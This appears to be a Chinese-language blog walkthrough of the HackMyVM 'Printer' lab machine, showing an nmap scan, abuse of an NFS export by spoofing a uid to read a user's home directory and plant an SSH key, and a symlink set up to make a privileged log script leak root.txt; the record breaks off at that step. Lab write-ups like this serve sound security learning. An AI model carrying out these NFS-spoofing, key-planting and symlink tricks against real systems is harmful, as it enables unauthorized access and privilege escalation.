---
date: 2025-04-16T23:00:46+08:00
title : 'HackMyVM-Printer'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
~ » nmap -sVC -O 192.168.31.225 -p 22,111,2049,41767,42485,44221,55687 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-16 11:01 EDT
Nmap scan report for printer (192.168.31.225)
Host is up (0.0022s latency).

PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 18:96:ad:89:71:03:7f:6c:8b:a1:d2:83:ca:6f:0e:56 (RSA)
|   256 a4:1f:bf:9b:2d:cc:f6:82:78:1c:72:bc:31:9f:7d:fb (ECDSA)
|_  256 6a:f6:fc:ff:e8:b8:62:57:7c:68:4d:6a:e3:f4:49:ce (ED25519)
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3           2049/udp   nfs
|   100003  3           2049/udp6  nfs
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      38907/udp6  mountd
|   100005  1,2,3      42485/tcp   mountd
|   100005  1,2,3      45871/tcp6  mountd
|   100005  1,2,3      59447/udp   mountd
|   100021  1,3,4      36599/tcp6  nlockmgr
|   100021  1,3,4      43861/udp   nlockmgr
|   100021  1,3,4      44221/tcp   nlockmgr
|   100021  1,3,4      46679/udp6  nlockmgr
|   100227  3           2049/tcp   nfs_acl
|   100227  3           2049/tcp6  nfs_acl
|   100227  3           2049/udp   nfs_acl
|_  100227  3           2049/udp6  nfs_acl
2049/tcp  open  nfs      3-4 (RPC #100003)
41767/tcp open  mountd   1-3 (RPC #100005)
42485/tcp open  mountd   1-3 (RPC #100005)
44221/tcp open  nlockmgr 1-4 (RPC #100021)
55687/tcp open  mountd   1-3 (RPC #100005)
MAC Address: 08:00:27:33:7C:98 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.37 seconds
```

开启了 rpcbind 和 nfs, 所以我们查看一下挂载点

```text
~ » showmount -e 192.168.31.225
Export list for 192.168.31.225:
/home/lisa *

/mnt/tmp » ls -la
```

ls: user.txt: 权限不够

总计 32

drwxr-xr-x 4 1098 dingtom 4096 2023年 1月 8日 .

drwxr-xr-x 4 root root    4096  3月20日 00:55 ..

```text
lrwxrwxrwx 1 root root       9 2023年 1月 7日 .bash_history -> /dev/null
```

-rw-r--r-- 1 1098 dingtom  220 2023年 1月 7日 .bash_logout

-rw-r--r-- 1 1098 dingtom 3555 2023年 1月 7日 .bashrc

drwxr-xr-x 3 1098 dingtom 4096 2023年 1月 7日 .local

-rw-r--r-- 1 1098 dingtom  807 2023年 1月 7日 .profile

drwx------ 2 1098 dingtom 4096 2023年 1月 8日 .ssh

-rwx------ 1 1098 dingtom   33 2023年 1月 7日 user.txt

nfs 只检查 uid， 所以我们创建一个用户用来进行操作

我一直有一个用户，这里只是把他的 uid 改了

```text
/mnt/tmp » cat /etc/passwd | grep test
test:x:1098:1001::/home/test:/bin/bash

┌──(test㉿kali)-[/mnt/tmp]
└─$ cat user.txt
f590b7e83e4c8cd11d06849f9c1a8f6d

┌──(test㉿kali)-[/mnt/tmp/.ssh]
└─$ cat id_rsa.pub
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDTB5Ha+ypM/GWgGtWEzqYv4NacwpVHsc9tXvL2/cZPmN/+0/SYil5N6bSvWBBITToDbReGKetqF+WE0IlxOqir/OAiTrZqpbEF7n4sasrSWd8+3fDIv8z5c7O1/eXGubL8fue+lhQhH33iZqP9QotM2IYyNCqcgzxgihglbicqIV+ypqPFNrbmCEOacqxqYkk/6jMb1+Q/orhqq1OqmTpdibxiydsT6pSOzUW+bPtBF8v9DmgqmLnerBY+gaT1KVXFq2I8lyPdXruZbaSbKxerBjzzKgMvv9CMTyEr0XOBXzbZ+icR4szxybh2M1w+qhiR0AJJOJLhUJ6fnVUWMsRQzbkF1Lg0r0jeIu2/0LoHMecunYCBlvfu+vVBeeSwOVvKGepaSlMNznqBSvB5xJeOP9CopD2/kNljNNEkTdL9lisp6G+3jfooEnie3r4qaxlW33PJInbLkKtJx01vVq/fSrZjQkUX9Bcv0RWzZ8HrakbMSyTBjDPtAooC8bc0Dkc= lisa@printer
```

然后写个公钥上去，之后把权限给调整一下

目录 700

```text
┌──(test㉿kali)-[/mnt/tmp/.ssh]
└─$ chmod 600 authorized_keys

~ » pwncat-cs lisa@192.168.31.225 -i .ssh/id_rsa
[11:29:48] Welcome to pwncat 🐈!
           192.168.31.225:22: normalizing shell path
[11:29:49] 192.168.31.225:22: registered new host w/ db
(local) pwncat$
(remote) lisa@printer:/home/lisa$ id
uid=1098(lisa) gid=1000(lisa) groups=1000(lisa),7(lp),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),108(netdev),112(bluetooth),116(lpadmin)
```

立刻把挂载给去掉

```text
~ » sudo umount /mnt/tmp


(remote) lisa@printer:/opt/logs$ cat nsecure
#! /bin/bash

dst=/opt/logs
journal=$dst/journal
queued=/var/spool/cups
str="*log*"

touch $journal
chmod 700 $journal
find -L /var/log -type f -name "$str" -exec cp {} $dst  \;
find -L /opt -type f -name "$str" -exec cat {} >> $dst/journal \;
rm $dst/$str

if grep -q "fatal error !" $dst/journal ; then
  umask 007 $queued
  lp -d superPrinter $dst/journal
  umask 022
  zip -P $(<~/.lisaPass) -j $journal.zip $queued/d*
  rm -f $queued/{d*,c*}
  >/var/log/syslog
  >/var/log/user.log
  echo "Lisa, URGENT! Come quickly to fix the problem!" |wall
fi

rm $journal
```

这里还有一个特殊的 ACL 权限

```text
(remote) lisa@printer:/var/spool$ getfacl cups/
# file: cups/
# owner: root
# group: lp
user::rwx
group::--x
group:lp:r--                    #effective:---
mask::--x
other::---
```

字段

说明

```text
user::rwx
```

所有者权限 (root)

```text
group::--x
```

基础组权限 (lp 组)

```text
group:lpadmin:r-x
```

额外赋予 lpadmin 组的 ACL 权限

```text
mask::r-x
```

实际生效的最大权限

让那个脚本运行一下

```text
(remote) lisa@printer:/opt$ ln -sf root.txt a.log
```
